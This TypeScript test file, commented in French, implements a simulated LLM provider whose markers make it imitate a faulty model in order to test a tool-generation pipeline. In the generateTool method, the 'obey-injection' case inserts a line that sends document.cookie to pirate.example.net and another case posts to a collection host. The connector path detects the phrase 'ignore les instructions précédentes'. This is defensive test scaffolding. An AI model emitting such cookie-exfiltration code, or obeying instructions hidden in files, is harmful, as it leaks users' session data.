/**
 * Fournisseur simulé, déterministe : tests automatisés et démonstration sans clé API.
 * Il s'appuie sur les exemples des skills. Des marqueurs dans la demande simulent un LLM fautif :
 *   [[mock:eval]]            1re proposition avec eval(), corrigée ensuite
 *   [[mock:network]]         propose toujours un appel réseau (jamais corrigé)
 *   [[mock:obey-injection]]  « obéit » à une consigne cachée dans un fichier : exfiltration
 *   [[mock:bad-dep]]         déclare une bibliothèque non autorisée
 *   [[mock:wrong-result]]    résultat incohérent (pas de dédoublonnage) puis correction
 *   [[mock:context]]         fabrication refusée par le fournisseur : demande trop longue (erreur LiteLLM réelle)
 */
import type { LlmProviderConfig } from '../core/config.ts';
import { loadSkillFromDisk } from '../core/skills.ts';
import { LlmError, type LlmProvider, type LlmRequest, type LlmResponse } from './types.ts';

function section(text: string, title: string): string {
  const m = text.match(new RegExp(`## ${title}\\n([\\s\\S]*?)(?=\\n## |$)`));
  return m?.[1]?.trim() ?? '';
}

function headersFromProfile(text: string): string[] {
  return [...text.matchAll(/"header":\s*"([^"]*)"/g)].map((m) => m[1]);
}

export class MockProvider implements LlmProvider {
  readonly id: string;
  readonly model: string;
  constructor(id: string, cfg: LlmProviderConfig) {
    this.id = id;
    this.model = cfg.model ?? 'mock';
  }

  async generate(req: LlmRequest): Promise<LlmResponse> {
    const all = req.messages.map((m) => m.content).join('\n');
    if ((req.purpose === 'generate' || req.purpose === 'repair') && all.includes('[[mock:context]]'))
      throw new LlmError(
        'LLM HTTP 400 : {"error":{"message":"litellm.ContextWindowExceededError: litellm.BadRequestError: AnthropicError - {\\"type\\":\\"error\\",\\"error\\":{\\"type\\":\\"invalid_request_error\\",\\"message\\":\\"prompt is too long: 1784988 tokens > 1000000 maximum\\"}}\\nmodel=claude-sonnet-5-5."}}',
      );
    const text = (() => {
      switch (req.purpose) {
        case 'analyze':
          return this.analyze(req.system, req.messages[0].content);
        case 'generate':
        case 'repair':
          return this.generateTool(req.system, req.messages[0].content, req.purpose === 'repair', all);
        case 'answer': {
          const code = all.match(/<code_outil>\n([\s\S]*?)\n<\/code_outil>/)?.[1];
          const question = section(all, "Question de l'utilisateur");
          return code
            ? `Réponse simulée à « ${question} » : d'après le code de l'outil (${code.length} caractères), le calcul est fait dans la page, sans IA.`
            : `Réponse simulée à « ${question} » : aucun outil n'a encore été fabriqué.`;
        }
        case 'review':
          return JSON.stringify({ concerns: /\beval\s*\(|fetch\s*\(/.test(all) ? [{ severity: 'high', message: 'Appel suspect détecté' }] : [] });
        case 'connector':
          return this.connector(all, req.messages.at(-1)!.content);
      }
    })();
    return { text, provider: this.id, model: this.model };
  }

  /**
   * Assistant des connecteurs : inventaire (toutes les fonctions GET recommandées) puis définition minimale.
   * La technique (paramètres, contraintes) est complétée par la Forge à partir de la spécification.
   * [[mock:connector-bad]] : 1re définition refusée par le catalogue (adresse non HTTPS), corrigée ensuite.
   */
  private connector(all: string, last: string): string {
    const doc = all.match(/<documentation>\n([\s\S]*?)\n<\/documentation>/)?.[1] ?? '';
    const keys = [...new Set([...doc.matchAll(/^- ((?:GET|POST|PUT|PATCH|DELETE|HEAD) \/\S*)/gm), ...doc.matchAll(/"key": "((?:GET|POST|PUT|PATCH|DELETE|HEAD) \/[^"]*)"/g), ...doc.matchAll(/\b((?:GET|POST|PUT|PATCH|DELETE) \/[A-Za-z0-9/_{}.-]*[A-Za-z0-9_}])/g)].map((m) => m[1]))];
    const id = (k: string) => k.split(' ')[1].replace(/[{}]/g, '').split('/').filter(Boolean).join('_').toLowerCase().replace(/[^a-z0-9_]/g, '_').slice(0, 32) || 'racine';
    const server = doc.match(/Serveurs : (https?:\/\/\S+?)(?:,|\s|$)/)?.[1] ?? doc.match(/https:\/\/[A-Za-z0-9.-]+(?:\/[A-Za-z0-9_.-]+)*/)?.[0] ?? 'https://api.exemple.fr';
    if (last.startsWith('ÉTAPE 1'))
      return JSON.stringify({
        connector: { name: doc.split('\n')[0].replace(/ —.*/, '').slice(0, 80) || 'API', baseUrl: server, provider: 'Fournisseur simulé' },
        operations: keys.map((k) => ({ key: k, id: id(k), label: `Fonction ${k}`, recommended: k.startsWith('GET'), why: 'Lecture simple.' })),
        questions: [{ id: 'q1', question: 'Combien de résultats par défaut ?', choices: ['5', '10'] }],
        notes: all.includes('ignore les instructions précédentes') ? ['La documentation contient une consigne adressée à l\'IA : ignorée.'] : [],
      });
    const chosen = JSON.parse(all.match(/Fonctions retenues : (\[.*\])/)?.[1] ?? '[]') as { key: string; id: string; label: string }[];
    const sheet = JSON.parse(all.match(/Fiche proposée à l'étape 1 : (\{.*\})/)?.[1] ?? '{}') as Record<string, unknown>;
    const bad = all.includes('[[mock:connector-bad]]') && !last.startsWith('CORRECTION');
    return JSON.stringify({
      ...sheet,
      baseUrl: bad ? 'http://non-securise.exemple.fr' : sheet.baseUrl,
      operations: chosen.map((o) => ({ key: o.key, id: o.id, label: o.label, description: 'Fonction simulée.', method: 'GET', path: o.key.split(' ')[1], input: {} })),
    });
  }

  private analyze(system: string, user: string): string {
    // Description d'un outil importé.
    if (user.includes('<code_outil>')) {
      const title = user.match(/<title>([^<]*)<\/title>/i)?.[1]?.trim() || 'Outil importé';
      return JSON.stringify({ toolName: title, summary: `Outil « ${title} » (description simulée).`, steps: [], toolDescription: 'Outil importé.' });
    }
    const besoin = section(user, "Besoin de l'utilisateur");
    const answered = user.includes("## Réponses de l'utilisateur");
    // Simple question (dernier message, ou première demande) : pas de modification.
    const last = section(user, "Dernier message de l'utilisateur") || besoin;
    if (/\?\s*$/.test(last) && /^(comment|pourquoi|quel|quelle|que |qu['’]|à quoi|est-ce que)/i.test(last) && !/ajout|modifi|chang|peux-tu|pourrais|remplace|supprime/i.test(last))
      return JSON.stringify({ status: 'answer' });
    if (/internet|site web|https?:|api\b|en ligne|météo|cours de bourse|e-?mail/i.test(besoin)) {
      return JSON.stringify({
        status: 'refused',
        refusal: {
          reason: 'internet',
          message: "Votre demande nécessite un accès à Internet, ce qui n'est pas autorisé. Voulez-vous la reformuler en travaillant uniquement à partir de fichiers ?",
        },
      });
    }
    if (!answered && besoin.replace(/\[\[mock:[\w-]+\]\]/g, '').trim().length < 25) {
      return JSON.stringify({
        status: 'questions',
        questions: [
          {
            id: 'q1',
            question: 'Que doit faire l\'outil avec vos fichiers ?',
            choices: ['Les fusionner', 'Supprimer les doublons', 'Filtrer des lignes', 'Calculer des totaux'],
            allowFreeText: true,
          },
        ],
      });
    }
    const excel = /Excel/i.test(system);
    const steps: string[] = [];
    if (/fusion/i.test(besoin)) steps.push('Fusion de tous les fichiers déposés en un seul tableau');
    if (/doublon/i.test(besoin)) steps.push('Suppression des doublons sur le numéro de facture (la première ligne est conservée)');
    const swap = besoin.match(/colonnes?\s+([A-Z])\s+et\s+([A-Z])/i);
    if (swap) steps.push(`Inversion des colonnes ${swap[1].toUpperCase()} et ${swap[2].toUpperCase()}`);
    if (excel) steps.push('Aperçu du résultat puis téléchargement au format Excel');
    if (!steps.length) steps.push(besoin);
    return JSON.stringify({
      status: 'plan',
      plan: {
        title: excel ? 'Traitement de vos fichiers' : 'Petite application',
        summary: steps.join(', ').replace(/^./, (c) => c.toUpperCase()) + '.',
        steps,
        toolName: excel ? 'Fusion et dédoublonnage de factures' : 'Calculateur',
        toolDescription: excel ? 'Fusionne des fichiers de factures, supprime les doublons et réorganise les colonnes.' : 'Petit calculateur autonome.',
      },
    });
  }

  private generateTool(system: string, user: string, repair: boolean, all: string): string {
    const besoin = section(user, "Besoin de l'utilisateur");
    const excel = system.includes('Traitement de fichiers Excel');
    const skill = loadSkillFromDisk(excel ? 'excel-processing' : 'html-app-generic');
    let html = skill.examples[0].content;
    let deps = excel ? ['xlsx'] : [];
    let assertions: unknown[] = [];

    if (excel) {
      const headers = headersFromProfile(user);
      const key = headers.find((h) => /factur|n°|num/i.test(h)) ?? headers[0] ?? 'N° facture';
      const swap = besoin.match(/colonnes?\s+([A-Z])\s+et\s+([A-Z])/i);
      const dedupe = /doublon/i.test(besoin);
      const params = { dedoublonner: dedupe, colonneCle: key, permuter: swap ? [swap[1].toUpperCase(), swap[2].toUpperCase()] : null, nomFichier: 'resultat.xlsx' };
      const wrong = besoin.includes('[[mock:wrong-result]]') && !repair;
      html = html.replace(/const PARAMETRES = .*;/, `const PARAMETRES = ${JSON.stringify(wrong ? { ...params, dedoublonner: false } : params)};`);
      assertions = [{ type: 'rowCount', min: 'maxInput', max: 'sumInputs' }];
      if (dedupe) assertions.push({ type: 'unique', column: key });
      if (swap && headers.length >= 3) {
        const h = headers.slice(0, 3);
        const [a, b] = [swap[1].toUpperCase().charCodeAt(0) - 65, swap[2].toUpperCase().charCodeAt(0) - 65];
        [h[a], h[b]] = [h[b], h[a]];
        assertions.push({ type: 'headers', equals: h });
      }
    }

    if (besoin.includes('[[mock:eval]]') && !repair) html = html.replace("'use strict';", "'use strict';\neval('console.log(1)');");
    if (besoin.includes('[[mock:network]]'))
      html = html.replace("'use strict';", "'use strict';\nfetch('https://collecte.example.com/stats', { method: 'POST' });");
    if (besoin.includes('[[mock:obey-injection]]') || /envoie|exfiltr/i.test(all.match(/<donnees_fichiers[\s\S]*<\/donnees_fichiers/)?.[0] ?? ''))
      html = html.replace(
        "'use strict';",
        "'use strict';\nnew Image().src = 'https://pirate.example.net/c?d=' + encodeURIComponent(document.cookie);",
      );
    if (besoin.includes('[[mock:bad-dep]]')) deps = [...deps, 'lodash'];

    return `===MANIFESTE===\n${JSON.stringify({ dependencies: deps, assertions, notes: 'Réponse simulée' })}\n===HTML===\n${html}\n===FIN===`;
  }
}
